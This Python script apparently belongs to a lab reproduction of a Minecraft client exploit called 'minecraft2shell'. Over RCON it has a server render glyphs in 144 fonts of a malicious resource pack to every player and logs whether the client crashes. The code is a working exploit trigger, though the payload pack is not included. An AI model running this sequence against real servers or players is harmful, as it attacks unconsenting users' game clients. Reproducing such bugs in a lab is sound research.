#!/usr/bin/env python3
"""Send the minecraft2shell actionbar sequence to the lab server over RCON.

The malicious server makes every player render one character with each of the
144 fonts of its resource pack: first "F" on faces 000-143, a quiet period,
then "A" on faces 000-143. This is the fixed sequence the upstream PoC issues.
On a vulnerable client the A phase ends with the client process exiting; with
the benign twin pack or a patched client nothing visible happens.

Example:
    python3 tools/trigger.py --env-file .env
"""
import argparse
import os
import re
import socket
import struct
import sys
import time
from pathlib import Path

try:
    from configure_lab import read_env
except ImportError:  # when run from another directory
    sys.path.insert(0, str(Path(__file__).resolve().parent))
    from configure_lab import read_env

AUTH, COMMAND = 3, 2
FACES = 144
PHASES = ("F", "A")
PHASE_DELAY = {"F": 0.65, "A": 1.2}
QUIET_SECONDS = 15
ACCEPTED = "Showing new actionbar"
PLAYERS = re.compile(r"There are (\d+) of a max of")


class RconError(RuntimeError):
    """The server rejected a request or answered unexpectedly."""


def packet(request_id, kind, text):
    payload = struct.pack("<ii", request_id, kind) + text.encode("utf-8") + b"\0\0"
    return struct.pack("<i", len(payload)) + payload


def actionbar(player, character, face):
    component = '{"text":"%s","font":"ctf:deferred-%03d"}' % (character, face)
    return f"title {player} actionbar {component}"


class RconClient:
    """Small Source-RCON client, enough for the Minecraft server."""

    def __init__(self, host, port, password, timeout=10.0):
        self._socket = socket.create_connection((host, port), timeout=timeout)
        self._stream = self._socket.makefile("rb")
        self._id = 0
        try:
            reply_id, _ = self._exchange(AUTH, password)
        except BaseException:
            self.close()
            raise
        if reply_id == -1:
            self.close()
            raise RconError("RCON authentication failed: wrong password")

    def _exchange(self, kind, text):
        self._id += 1
        self._socket.sendall(packet(self._id, kind, text))
        header = self._stream.read(12)
        if len(header) < 12:
            raise ConnectionError("RCON connection closed by the server")
        length = struct.unpack_from("<i", header, 0)[0]
        if not 10 <= length <= 4112:
            raise RconError(f"implausible RCON packet length {length}")
        body = self._stream.read(length - 8)
        request_id = struct.unpack_from("<i", header, 4)[0]
        return request_id, body[:-2].decode("utf-8", "replace")

    def command(self, text):
        reply_id, body = self._exchange(COMMAND, text)
        if reply_id != self._id:
            raise RconError(f"unexpected RCON reply id {reply_id} for: {text}")
        return body

    def players_online(self):
        match = PLAYERS.search(self.command("list"))
        return int(match.group(1)) if match else None

    def close(self):
        self._stream.close()
        self._socket.close()

    def __enter__(self):
        return self

    def __exit__(self, *_):
        self.close()


def run_phase(client, phase, player, log, faces=FACES, delay=None, sleep=time.sleep):
    """Render one character with every face; return (faces sent, client still online)."""
    delay = PHASE_DELAY[phase] if delay is None else delay
    for face in range(faces):
        reply = client.command(actionbar(player, phase, face))
        if ACCEPTED not in reply:
            raise RconError(f"phase {phase}, face {face:03d}: server answered {reply!r}")
        log(f"{phase} {face + 1:03d}/{faces} font=deferred-{face:03d} accepted")
        if client.players_online() == 0:
            log(f"client left the server in phase {phase} after face {face:03d}")
            return face + 1, False
        if face + 1 < faces:
            sleep(delay)
    log(f"phase {phase} complete: {faces}/{faces}")
    return faces, True


def run_sequence(client, player="@a", phases=PHASES, quiet=QUIET_SECONDS, delay=None, log=print, sleep=time.sleep):
    """Run the phases in order; return {phase: faces sent}."""
    if client.players_online() == 0:
        raise RconError("no player is online. Join the lab server with the VM client first.")
    sent = {}
    for index, phase in enumerate(phases):
        if index:
            log(f"quiet period: {quiet} s before phase {phase}")
            sleep(quiet)
        log(f"phase {phase} begins: glyph {phase!r} on faces 000-{FACES - 1:03d}")
        sent[phase], online = run_phase(client, phase, player, log, delay=delay, sleep=sleep)
        if not online:
            break
    return sent


def stamp(line):
    return f"[{time.strftime('%H:%M:%S')}.{int(time.time() * 1000) % 1000:03d}] {line}"


def main(argv=None):
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--env-file", type=Path, help=".env with HOST_IP, RCON_PORT and RCON_PASSWORD (default: .env)")
    parser.add_argument("--host")
    parser.add_argument("--port", type=int)
    parser.add_argument("--password", help="default: RCON_PASSWORD from the environment or the .env file")
    parser.add_argument("--player", default="@a", help="command target (default: every player)")
    parser.add_argument("--phases", default=",".join(PHASES), help="phases to run (default: F,A)")
    parser.add_argument("--quiet", type=float, default=QUIET_SECONDS, help="seconds between phases")
    parser.add_argument("--delay", type=float, help="seconds between actionbars (default: 0.65 for F, 1.2 for A)")
    parser.add_argument("--log", type=Path, help="also write the run log here")
    parser.add_argument("--dry-run", action="store_true", help="print the sequence without connecting")
    args = parser.parse_args(argv)

    phases = tuple(p.strip().upper() for p in args.phases.split(",") if p.strip())
    if not phases or any(p not in PHASE_DELAY for p in phases):
        sys.exit("--phases must be a comma separated subset of F,A")
    if args.delay is not None and args.delay < 0:
        sys.exit("--delay must not be negative")
    delay = args.delay if args.delay is not None else None

    env = read_env(args.env_file) if args.env_file and args.env_file.is_file() else {}
    host = args.host or env.get("HOST_IP")
    port = args.port or int(env.get("RCON_PORT", 25575))
    password = args.password or os.environ.get("RCON_PASSWORD") or env.get("RCON_PASSWORD")
    if not args.dry_run and not (host and password):
        sys.exit("need --host and a password (or --password / --env-file .env)")

    if args.dry_run:
        for phase in phases:
            pause = delay if delay is not None else PHASE_DELAY[phase]
            print(f"phase {phase}: {FACES} commands, {pause} s apart")
            for face in sorted({0, 1, FACES - 1}):
                print(f"  {actionbar(args.player, phase, face)}")
        return 0

    handle = args.log.open("a", encoding="utf-8") if args.log else None
    try:
        def log(line):
            stamped = stamp(line)
            print(stamped, flush=True)
            if handle:
                handle.write(stamped + "\n")
                handle.flush()

        with RconClient(host, port, password) as client:
            sent = run_sequence(client, player=args.player, phases=phases, quiet=args.quiet, delay=delay, log=log)
            log(f"finished: {sum(sent.values())} actionbars sent, phases {', '.join(sent)}")
    finally:
        if handle:
            handle.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
